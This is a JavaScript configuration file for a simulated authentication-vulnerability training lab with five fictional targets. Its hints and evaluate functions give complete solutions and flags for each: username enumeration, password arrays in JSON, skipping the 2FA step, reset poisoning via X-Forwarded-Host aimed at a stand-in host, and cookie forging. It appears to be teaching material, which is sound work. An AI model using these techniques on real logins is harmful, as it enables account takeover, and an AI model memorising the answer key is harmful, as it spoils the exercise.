/**
 * Exploit Playground Configuration: Authentication Vulnerabilities
 * 5 mixed, unassisted targets testing verbose username enumeration, JSON password arrays,
 * 2FA Step-2 direct bypass, X-Forwarded-Host reset poisoning, and stay-logged-in cookie forging.
 */
import { CANDIDATE_PASSWORDS, makeStayLoggedInCookie, parseAuthInput, md5Hex } from '../../engines/auth-engine.js?v=20261204a';

export const arenaScenarios = [
    {
        id: 'auth-target-1',
        stage: 'TARGET 01',
        name: 'RoastLedger Portal',
        domain: 'portal.roastledger.internal',
        method: 'POST',
        endpointPrefix: '/login  →  ',
        defaultInput: 'username=guest&password=123',
        baseDir: 'Verbose error strings ("Invalid username" vs "Incorrect password")',
        targetFile: 'FLAG{AUTH_ENUM_ROASTLEDGER_1102}',
        missionText: 'RoastLedger returns different error messages when a username is missing vs. when only the password is wrong. Probe usernames on /login to spot the real account, then find its matching password.',
        hints: [
            'Send "username=carlos&password=123" vs "username=guest&password=123" and compare the exact error text.',
            '"carlos" replies "Incorrect password", confirming the account exists! Known password is one of the first 5 entries in CANDIDATE_PASSWORDS (123456, password, espresso, qwerty, roast2026).',
            'Sign in using username=carlos and password=roast2026.'
        ],
        hintText: 'Spot which username produces "Incorrect password" (carlos), then log in with roast2026.',
        evaluate: (rawInput) => {
            const p = parseAuthInput(rawInput);
            const u = (p.params.username || '').toLowerCase();
            const pw = p.params.password || '';
            if (u === 'carlos' && pw === 'roast2026') {
                return {
                    blocked: false,
                    canonical: 'FLAG{AUTH_ENUM_ROASTLEDGER_1102}',
                    statusCode: '302 Found',
                    output: 'HTTP/1.1 302 Found\nLocation: /my-account?id=carlos\nSet-Cookie: session=rl_carlos_991\n\nWelcome, carlos!\nFLAG{AUTH_ENUM_ROASTLEDGER_1102}',
                    feedback: 'Account found and signed in as carlos! RoastLedger\'s verbose error leaked the real account cleanly.'
                };
            }
            if (u === 'carlos') {
                return {
                    blocked: false,
                    canonical: 'VALID_USER',
                    statusCode: '200 OK',
                    output: 'HTTP/1.1 200 OK\n\nIncorrect password (Account "carlos" exists!)',
                    feedback: '"carlos" returned "Incorrect password" instead of "Invalid username"! Try the roast-themed candidate password.'
                };
            }
            return {
                blocked: false,
                canonical: 'UNKNOWN_USER',
                statusCode: '200 OK',
                output: 'HTTP/1.1 200 OK\n\nInvalid username',
                feedback: `"${u || '(empty)'}" returned "Invalid username". Test another username such as carlos.`
            };
        }
    },
    {
        id: 'auth-target-2',
        stage: 'TARGET 02',
        name: 'EspressoPay JSON API',
        domain: 'api.espressopay.internal',
        method: 'POST',
        endpointPrefix: '/v1/login  →  ',
        defaultInput: '{"username":"carlos","password":"123456"}',
        baseDir: '1-request limit per IP + JSON array coercion',
        targetFile: 'FLAG{AUTH_JSON_ARRAY_EXPRESSO_2240}',
        missionText: 'EspressoPay\'s JSON login locks an IP after 2 single-password tries, yet accepts typed JSON inputs on /v1/login. Find a way to test candidate passwords for carlos inside a single JSON request.',
        hints: [
            'Sending one password string at a time gets blocked cleanly. JSON lets you replace a string with [...] inside "password".',
            'Put multiple candidate guesses inside "password": ["123456","password","espresso","qwerty","roast2026","letmein","montoya","superman","hunter2","welcome1"].',
            'Send {"username":"carlos","password":["espresso","roast2026","hunter2","welcome1"]} (including "hunter2").'
        ],
        hintText: 'Replace the single password string with a JSON array of candidates including hunter2.',
        evaluate: (rawInput) => {
            const p = parseAuthInput(rawInput);
            if (!p.json) {
                return {
                    blocked: true,
                    reason: '400 Bad Request: Send valid JSON object.',
                    feedback: 'Provide valid JSON like {"username":"carlos","password":["...","..."]}.'
                };
            }
            const u = String(p.json.username || '').toLowerCase();
            const list = Array.isArray(p.json.password) ? p.json.password.map(String) : [String(p.json.password || '')];
            if (!Array.isArray(p.json.password)) {
                return {
                    blocked: false,
                    canonical: 'SINGLE_STRING',
                    statusCode: '200 OK',
                    output: 'HTTP/1.1 200 OK\nSingle password tested: mismatch (1/2 attempts used before IP lock).',
                    feedback: 'That only tested 1 string! Turn "password" into a JSON array [...] to test the batch in 1 request.'
                };
            }
            if (u === 'carlos' && list.includes('hunter2')) {
                return {
                    blocked: false,
                    canonical: 'FLAG{AUTH_JSON_ARRAY_EXPRESSO_2240}',
                    statusCode: '200 OK',
                    output: `HTTP/1.1 200 OK\nChecked ${list.length} passwords in ONE request → Match: "hunter2"\nSession Token: epay_carlos_jwt\n\nFLAG{AUTH_JSON_ARRAY_EXPRESSO_2240}`,
                    feedback: `Clean array bypass! Testing ${list.length} passwords inside one JSON request matched "hunter2" instantly!`
                };
            }
            return {
                blocked: false,
                canonical: 'ARRAY_MISS',
                statusCode: '200 OK',
                output: `HTTP/1.1 200 OK\nChecked ${list.length} passwords inside 1 request — none matched.`,
                feedback: `Array mode worked (${list.length} checked)! Include more Bean Counter candidate passwords such as hunter2.`
            };
        }
    },
    {
        id: 'auth-target-3',
        stage: 'TARGET 03',
        name: 'BaristaVault 2FA',
        domain: 'vault.barista.internal',
        method: 'GET',
        endpointPrefix: 'Request  →  ',
        defaultInput: '/login2?session=carlos_halfway',
        baseDir: '2FA Step-2 enforced on /login2 only; /my-account checks session',
        targetFile: 'FLAG{AUTH_2FA_SKIP_BARISTA_3391}',
        missionText: 'You cleared Step 1 for carlos and hold session=carlos_halfway while parked at /login2. Test whether carlos\'s protected account page truly verifies that Step 2 finished.',
        hints: [
            'Look at what route BaristaVault sends you to after Step 1 (/login2) vs. where your account actually lives (/my-account).',
            'Test whether /my-account bothers to check if Step 2 finished, or only checks if session=carlos_halfway exists.',
            'Request "/my-account?session=carlos_halfway" (or "/my-account Cookie: session=carlos_halfway").'
        ],
        hintText: 'Request /my-account directly while carrying session=carlos_halfway.',
        evaluate: (rawInput) => {
            const p = parseAuthInput(rawInput);
            const path = p.path || '';
            const sess = p.cookies.session || p.params.session || '';
            if (path.startsWith('/my-account') && sess === 'carlos_halfway') {
                return {
                    blocked: false,
                    canonical: 'FLAG{AUTH_2FA_SKIP_BARISTA_3391}',
                    statusCode: '200 OK',
                    output: 'HTTP/1.1 200 OK\nAccount: carlos (BaristaVault VIP)\n[2FA Step 2 skipped directly!]\n\nFLAG{AUTH_2FA_SKIP_BARISTA_3391}',
                    feedback: 'Bypassed! BaristaVault never checked an mfaPassed flag inside /my-account!'
                };
            }
            if (path.startsWith('/login2')) {
                return {
                    blocked: false,
                    canonical: 'AT_LOGIN2',
                    statusCode: '200 OK',
                    output: 'HTTP/1.1 200 OK\nEnter 4-digit OTP sent to carlos\'s phone.\n(Tip: What if you ask for /my-account directly with session=carlos_halfway?)',
                    feedback: 'You are waiting on /login2. Try jumping straight to /my-account with your session=carlos_halfway!'
                };
            }
            return {
                blocked: false,
                canonical: 'NO_SESSION',
                statusCode: '302 Found',
                output: 'HTTP/1.1 302 Found\nLocation: /login\nAttach session=carlos_halfway when requesting /my-account.',
                feedback: 'Carry session=carlos_halfway cleanly onto /my-account.'
            };
        }
    },
    {
        id: 'auth-target-4',
        stage: 'TARGET 04',
        name: 'BeanMail Recovery',
        domain: 'auth.beanmail.internal',
        method: 'POST',
        endpointPrefix: '/forgot-password  →  ',
        defaultInput: 'username=wiener',
        baseDir: 'Trusts X-Forwarded-Host when generating reset links',
        targetFile: 'FLAG{AUTH_RESET_POISON_BEANMAIL_4482}',
        missionText: 'BeanMail\'s password recovery builds reset links from incoming proxy headers, and carlos clicks his reset email immediately. Trick the recovery step into revealing carlos\'s token, then use it to reset his account.',
        hints: [
            'Step 1: Send "username=carlos" alongside "X-Forwarded-Host: trap.example" (separated by & or newline) to capture carlos\'s reset token.',
            'Check the response output to spot carlos\'s leaked token: tk_beanmail_441.',
            'Step 2: Send "temp-forgot-password-token=tk_beanmail_441&new-password-1=espresso&new-password-2=espresso"!'
        ],
        hintText: 'Poison carlos\'s reset with X-Forwarded-Host: trap.example to read tk_beanmail_441, then submit that token with new passwords.',
        evaluate: (rawInput) => {
            const p = parseAuthInput(rawInput);
            const xfh = p.headers['x-forwarded-host'] || p.params['x-forwarded-host'] || '';
            const token = p.params['temp-forgot-password-token'] || p.params.token || '';
            const np1 = p.params['new-password-1'] || p.params.password || '';
            const np2 = p.params['new-password-2'] || np1;
            const u = (p.params.username || '').toLowerCase();

            if (token === 'tk_beanmail_441' && np1 && np1 === np2) {
                return {
                    blocked: false,
                    canonical: 'FLAG{AUTH_RESET_POISON_BEANMAIL_4482}',
                    statusCode: '200 OK',
                    output: `HTTP/1.1 200 OK\ncarlos's BeanMail password reset to "${np1}"!\n\nFLAG{AUTH_RESET_POISON_BEANMAIL_4482}`,
                    feedback: 'Account compromised! Redeeming the poisoned token reset carlos\'s BeanMail password cleanly!'
                };
            }
            if (u === 'carlos' && xfh) {
                return {
                    blocked: false,
                    canonical: 'TOKEN_LEAKED',
                    statusCode: '200 OK',
                    output: `HTTP/1.1 200 OK\nSent reset link using https://${xfh}/...\n\n[Attacker Log] carlos clicked the link!\nCaptured: temp-forgot-password-token=tk_beanmail_441\n\nNow submit temp-forgot-password-token=tk_beanmail_441&new-password-1=espresso&new-password-2=espresso!`,
                    feedback: 'Captured tk_beanmail_441 from carlos\'s click! Now submit that token with matching new-password-1 & new-password-2.'
                };
            }
            return {
                blocked: false,
                canonical: 'NORMAL_MAIL',
                statusCode: '200 OK',
                output: `HTTP/1.1 200 OK\nReset email sent using default Host: auth.beanmail.internal.\nInclude "username=carlos" and "X-Forwarded-Host: trap.example" to poison the link!`,
                feedback: 'Normal reset used the default Host. Add X-Forwarded-Host: trap.example for username=carlos.'
            };
        }
    },
    {
        id: 'auth-target-5',
        stage: 'TARGET 05',
        name: 'Loyalty Cookie Cracker',
        domain: 'vip.beancounter.internal',
        method: 'GET',
        endpointPrefix: '/my-account  →  ',
        defaultInput: `Cookie: stay-logged-in=${makeStayLoggedInCookie('wiener', 'peter')}`,
        baseDir: 'Cookie format: Base64(username + ":" + md5(password))',
        targetFile: 'FLAG{AUTH_STAY_COOKIE_FORGE_5590}',
        missionText: 'Final Playground Target: Loyalty auto-login verifies Cookie: stay-logged-in formatted cleanly using your own wiener cookie\'s pattern. Identify the encoding/hash formula from your own cookie, forge a valid stay-logged-in cookie for carlos from the candidate list, and access /my-account! (Tip: test guesses with "FORGE:carlos:<guess>" or paste exact Base64).',
        hints: [
            'Target format is Base64("carlos:" + md5(password)). Compute or forge it against candidate passwords from Bean Counter ("espresso", "roast2026", "letmein").',
            'If you want to verify the hash of a guess, test "FORGE:carlos:espresso" or compute md5("espresso") = "' + md5Hex('espresso') + '".',
            'Submit "Cookie: stay-logged-in=' + makeStayLoggedInCookie('carlos', 'espresso') + '"!'
        ],
        hintText: 'Forge Base64("carlos:" + md5("espresso")) as Cookie: stay-logged-in=...',
        evaluate: (rawInput) => {
            const targetCookie = makeStayLoggedInCookie('carlos', 'espresso');
            const trimmed = String(rawInput || '').trim();
            if (/^FORGE:/i.test(trimmed)) {
                const [, user = '', pw = ''] = trimmed.split(':');
                const forged = makeStayLoggedInCookie(user.trim(), pw.trim());
                if (user.trim().toLowerCase() === 'carlos' && pw.trim() === 'espresso') {
                    return {
                        blocked: false,
                        canonical: 'FLAG{AUTH_STAY_COOKIE_FORGE_5590}',
                        statusCode: '200 OK',
                        output: `Forged Cookie: stay-logged-in=${forged}\nHTTP/1.1 200 OK\nSigned in as VIP: carlos!\n\nFLAG{AUTH_STAY_COOKIE_FORGE_5590}`,
                        feedback: `Forged ${forged} cleanly and logged into carlos's VIP loyalty account!`
                    };
                }
                return {
                    blocked: false,
                    canonical: 'FORGE_MISS',
                    statusCode: '302 Found',
                    output: `Forged: stay-logged-in=${forged}\nHTTP/1.1 302 Redirect → /login (wrong password for ${user || 'carlos'}).`,
                    feedback: `Forged ${forged}, yet /my-account rejected it! Try another candidate password for carlos (e.g. espresso).`
                };
            }

            const p = parseAuthInput(rawInput);
            const cVal = p.cookies['stay-logged-in'] || p.params['stay-logged-in'] || '';
            if (cVal === targetCookie) {
                return {
                    blocked: false,
                    canonical: 'FLAG{AUTH_STAY_COOKIE_FORGE_5590}',
                    statusCode: '200 OK',
                    output: `HTTP/1.1 200 OK\nAuto-authenticated VIP: carlos!\nDecoded cookie matches Base64(carlos:md5(espresso)).\n\nFLAG{AUTH_STAY_COOKIE_FORGE_5590}`,
                    feedback: 'Bullseye! Exact Base64(carlos:md5(espresso)) cookie authenticated you as carlos!'
                };
            }
            return {
                blocked: false,
                canonical: 'COOKIE_MISS',
                statusCode: '302 Found',
                output: 'HTTP/1.1 302 Redirect → /login (Cookie was not carlos\'s valid token).\nSend Cookie: stay-logged-in=<base64> or FORGE:carlos:<guess>.',
                feedback: 'Not carlos\'s VIP cookie yet—compute Base64(carlos:md5(espresso)) or test FORGE:carlos:<guess>.'
            };
        }
    }
];
